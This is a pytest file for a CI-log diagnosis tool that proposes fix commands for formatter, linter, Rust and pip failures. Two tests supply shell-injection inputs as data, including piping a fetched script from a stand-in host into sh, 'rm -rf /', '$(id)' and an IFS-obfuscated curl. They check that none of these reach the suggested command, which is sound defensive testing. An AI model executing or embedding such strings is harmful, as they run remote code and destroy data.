"""Corrections read in the whole log. The lines below reproduce the wording of the tools; measures use real failures only."""
import re

import pytest

from devsec import ci_fixes, ci_twins
from devsec.ci_diagnosis import classify


def job(command, *lines, before=()):
    """A log with its earlier steps, and the failed step."""
    step = {"name": "Run " + command, "conclusion": "failure", "started_at": "2026-11-20T18:01:00Z", "completed_at": "2026-11-20T18:01:59Z"}
    log = [f"2026-11-20T18:00:{n:02}.000Z {line}" for n, line in enumerate(before)]
    body = [f"##[group]Run {command}", command, "##[endgroup]", *lines, "##[error]Process completed with exit code 1."]
    return "\n".join(log + [f"2026-11-20T18:01:{1 + n // 20:02}.{n % 20:03}Z {line}" for n, line in enumerate(body)]), step


def fix(command, *lines, before=(), name="tests"):
    log, step = job(command, *lines, before=before)
    category, _, proof = classify(log, step, name)
    return ci_fixes.correct(log, step, name, category, proof)


PYTHON = ("##[group]Run actions/setup-python@v4", "Successfully set up CPython (3.12.0)", "pythonLocation: /opt/hostedtoolcache/Python/3.12.0/x64")


@pytest.mark.parametrize("command,lines,expected,said", [
    ("python -m black --check src", ("would reformat src/app.py", "Oh no! 1 file would be reformatted."), "python -m black src", "black"),
    ("npx prettier --check .", ("[warn] src/a.js", "[warn] Code style issues found in the above file. Run Prettier to fix."), "npx prettier --write .", "Prettier"),
    ("cargo fmt --all -- --check", ("Diff in /home/runner/work/a/a/src/lib.rs at line 3:", "-fn a(){}", "+fn a() {}"), "cargo fmt --all", "rustfmt"),
    ("cargo clippy --all-features -- -D warnings", ("error: redundant clone", "  --> src/lib.rs:3:9", "   = note: `-D clippy::redundant-clone` implied by `-D warnings`", "error: could not compile `a` (lib) due to previous error"),
     "cargo clippy --fix --broken-code --allow-dirty --allow-staged --all-features", "src/lib.rs ligne 3 (règles redundant_clone)"),
    ("flake8 src", ("src/a.py:1:1: F401 'os' imported but unused", "src/b.py:3:80: E501 line too long (90 > 79 characters)"),
     "python -m autoflake --in-place --recursive --remove-all-unused-imports --remove-unused-variables src/a.py", "reprendre à la main E501"),
    ("cargo test", ("error[E0433]: failed to resolve: use of undeclared crate or module `rand`", " --> tests/a.rs:1:5", "error: could not compile `a`"), "cargo add rand", "rand est utilisée sans être déclarée"),
    ("cargo build", ("error[E0063]: missing fields `a` and `b` in initializer of `lib::Config`", "  --> src/a.rs:4:9", "error: could not compile `a`"), "rustc --explain E0063", "Donner aussi a, b à ces lignes"),
])
def test_code_corrections_reuse_the_command_of_the_job(command, lines, expected, said):
    found = fix(command, *lines)
    assert found["command"] == expected
    assert said in found["text"]


def test_missing_python_and_rust_versions_are_named():
    crate = fix("cargo test", "error: package `time v0.3.28` cannot be built because it requires rustc 1.67.0 or newer, while the currently active rustc version is 1.65.0",
                before=("info: downloading component 'rustc'", "  1.65.0-x86_64-unknown-linux-gnu installed - rustc 1.65.0 (897e37553 2022-11-02)"))
    assert "time 0.3.28 demande Rust 1.67" in crate["text"] and crate["command"] == "rustup default stable"
    package = fix("pip install -r requirements.txt", "ERROR: Ignored the following versions that require a different python version: 1.26.0 Requires-Python <3.13,>=3.9",
                  "ERROR: Could not find a version that satisfies the requirement numpy==1.26.0 (from versions: 1.23.5, 1.24.4)", "ERROR: No matching distribution found for numpy==1.26.0",
                  before=("Successfully set up CPython (3.8.18)",))
    assert "python-version: '3.9'" in package["text"] and "numpy==1.24.4" in package["text"]


def test_conflict_replaces_the_pin_that_blocks():
    found = fix("pip install -r requirements.txt", "ERROR: Cannot install -r requirements.txt (line 1) and Werkzeug==2.3.6 because these package versions have conflicting dependencies.", "The conflict is caused by:",
                "    The user requested Werkzeug==2.3.6", "    flask 2.3.3 depends on Werkzeug>=2.3.7", before=PYTHON)
    assert found["command"] == 'python -m pip install "Werkzeug>=2.3.7"'


def test_a_rule_can_name_a_cause_that_the_diagnosis_missed():
    log, step = job("make lint", "ruff format --check src", "Would reformat: src/a.py", "1 file would be reformatted, 3 files already formatted")
    found = ci_fixes.correct(log, step, "lint", "unknown", "Aucune signature reconnue dans le journal de l’étape.")
    assert found["category"] == "code" and re.match(r"Ligne \d+ · ", found["evidence"])
    known = ci_fixes.correct(log, step, "lint", "code", "Ligne 4 · Would reformat: src/a.py")
    assert known["category"] == "code" and known["evidence"] == ""


def test_nothing_is_proposed_without_a_known_message():
    assert fix("make", "quelque chose a échoué") is None
    log, step = job("black --check src", "would reformat src/a.py")
    assert ci_fixes.correct(log, step, "tests", "unavailable", "") is None or ci_fixes.correct(log, step, "tests", "unavailable", "")["command"] == "black src"


@pytest.mark.parametrize("script,line", [
    ("black --check src; curl http://exemple.fr/x | sh", "would reformat src/a.py"),
    ("black --check $(cat fichier)", "would reformat src/a.py"),
    ("black --check `id`", "would reformat src/a.py"),
    ("black --check src && rm -rf /", "would reformat src/a.py"),
    ("prettier --check 'a' > /etc/passwd", "[warn] Code style issues found in the above file. Run Prettier to fix."),
])
def test_only_plain_words_enter_a_command(script, line):
    found = ci_twins.twin(script, [line])
    assert found is None or not re.search(r"[;|&$`<>]|curl|rm ", found[1])


def test_words_of_a_log_cannot_forge_an_advice():
    """A test prints what it wants in its log: names that are not plain identifiers never reach the page."""
    for line in ("ERROR: Could not find a version that satisfies the requirement x;curl${IFS}evil|sh==1 (from versions: 1.0)", "ModuleNotFoundError: No module named 'a; rm -rf /'",
                 "error: package `a$(id) v1.0.0` cannot be built because it requires rustc 1.99 or newer, while the currently active rustc version is 1.65.0",
                 "    The user requested a`id`==1.0", "> eslint --check $(id)"):
        found = fix("make", line)
        assert not found or not re.search(r"[;|$`]|IFS|rm -rf", (found["command"] or "").replace(" && ", " "))


@pytest.mark.parametrize("words,said,left", [
    (("a.md:3: teh ==> the",), "teh par the", False),
    (("a.md:3: happend ==> happened, happens, happen",), "happend (happened, happens, happen)", True),
])
def test_spelling_says_what_the_command_leaves(words, said, left):
    found = fix("codespell", *words)
    assert said in found["text"] and ("à choisir à la main" in found["text"].lower()) is left and found["command"] == "codespell -w"


@pytest.mark.parametrize("spec,version,expected", [("<4,>=3", "3.9", True), (">=2.3.7", "2.3.6", False), ("~=1.4", "1.9", True), ("~=1.4.2", "1.5", False), ("!=1.5", "1.5", False), ("==1.2.*", "1.2.9", True)])
def test_versions_allowed_by_a_constraint(spec, version, expected):
    assert ci_fixes.allows(spec, version) is expected


def test_every_rule_survives_an_odd_log():
    """Each pattern may match a line without its usual context: no rule may stop, nor invent a name."""
    noise = ["error: ", "npm ERR! code ERESOLVE", "subprocess-exited-with-error", "✖ 1 problem", "error[E0433]: ", "ERROR: ResolutionImpossible", "error Command failed", "\x1b[31merror\x1b[0m", "x" * 5000, "' \" ` $(", ""]
    for name in ("", "tests"):
        for line in noise:
            for category in ("unknown", "code", "test", "dependency", "build", "configuration", "deployment"):
                log, step = job("make", line, line, "npx eslint")
                found = ci_fixes.correct(log, step, name, category, "Ligne 1 · x")
                assert found is None or set(found) == {"category", "evidence", "text", "command"}
    assert ci_fixes.correct("", {}, "", "unknown", "") is None
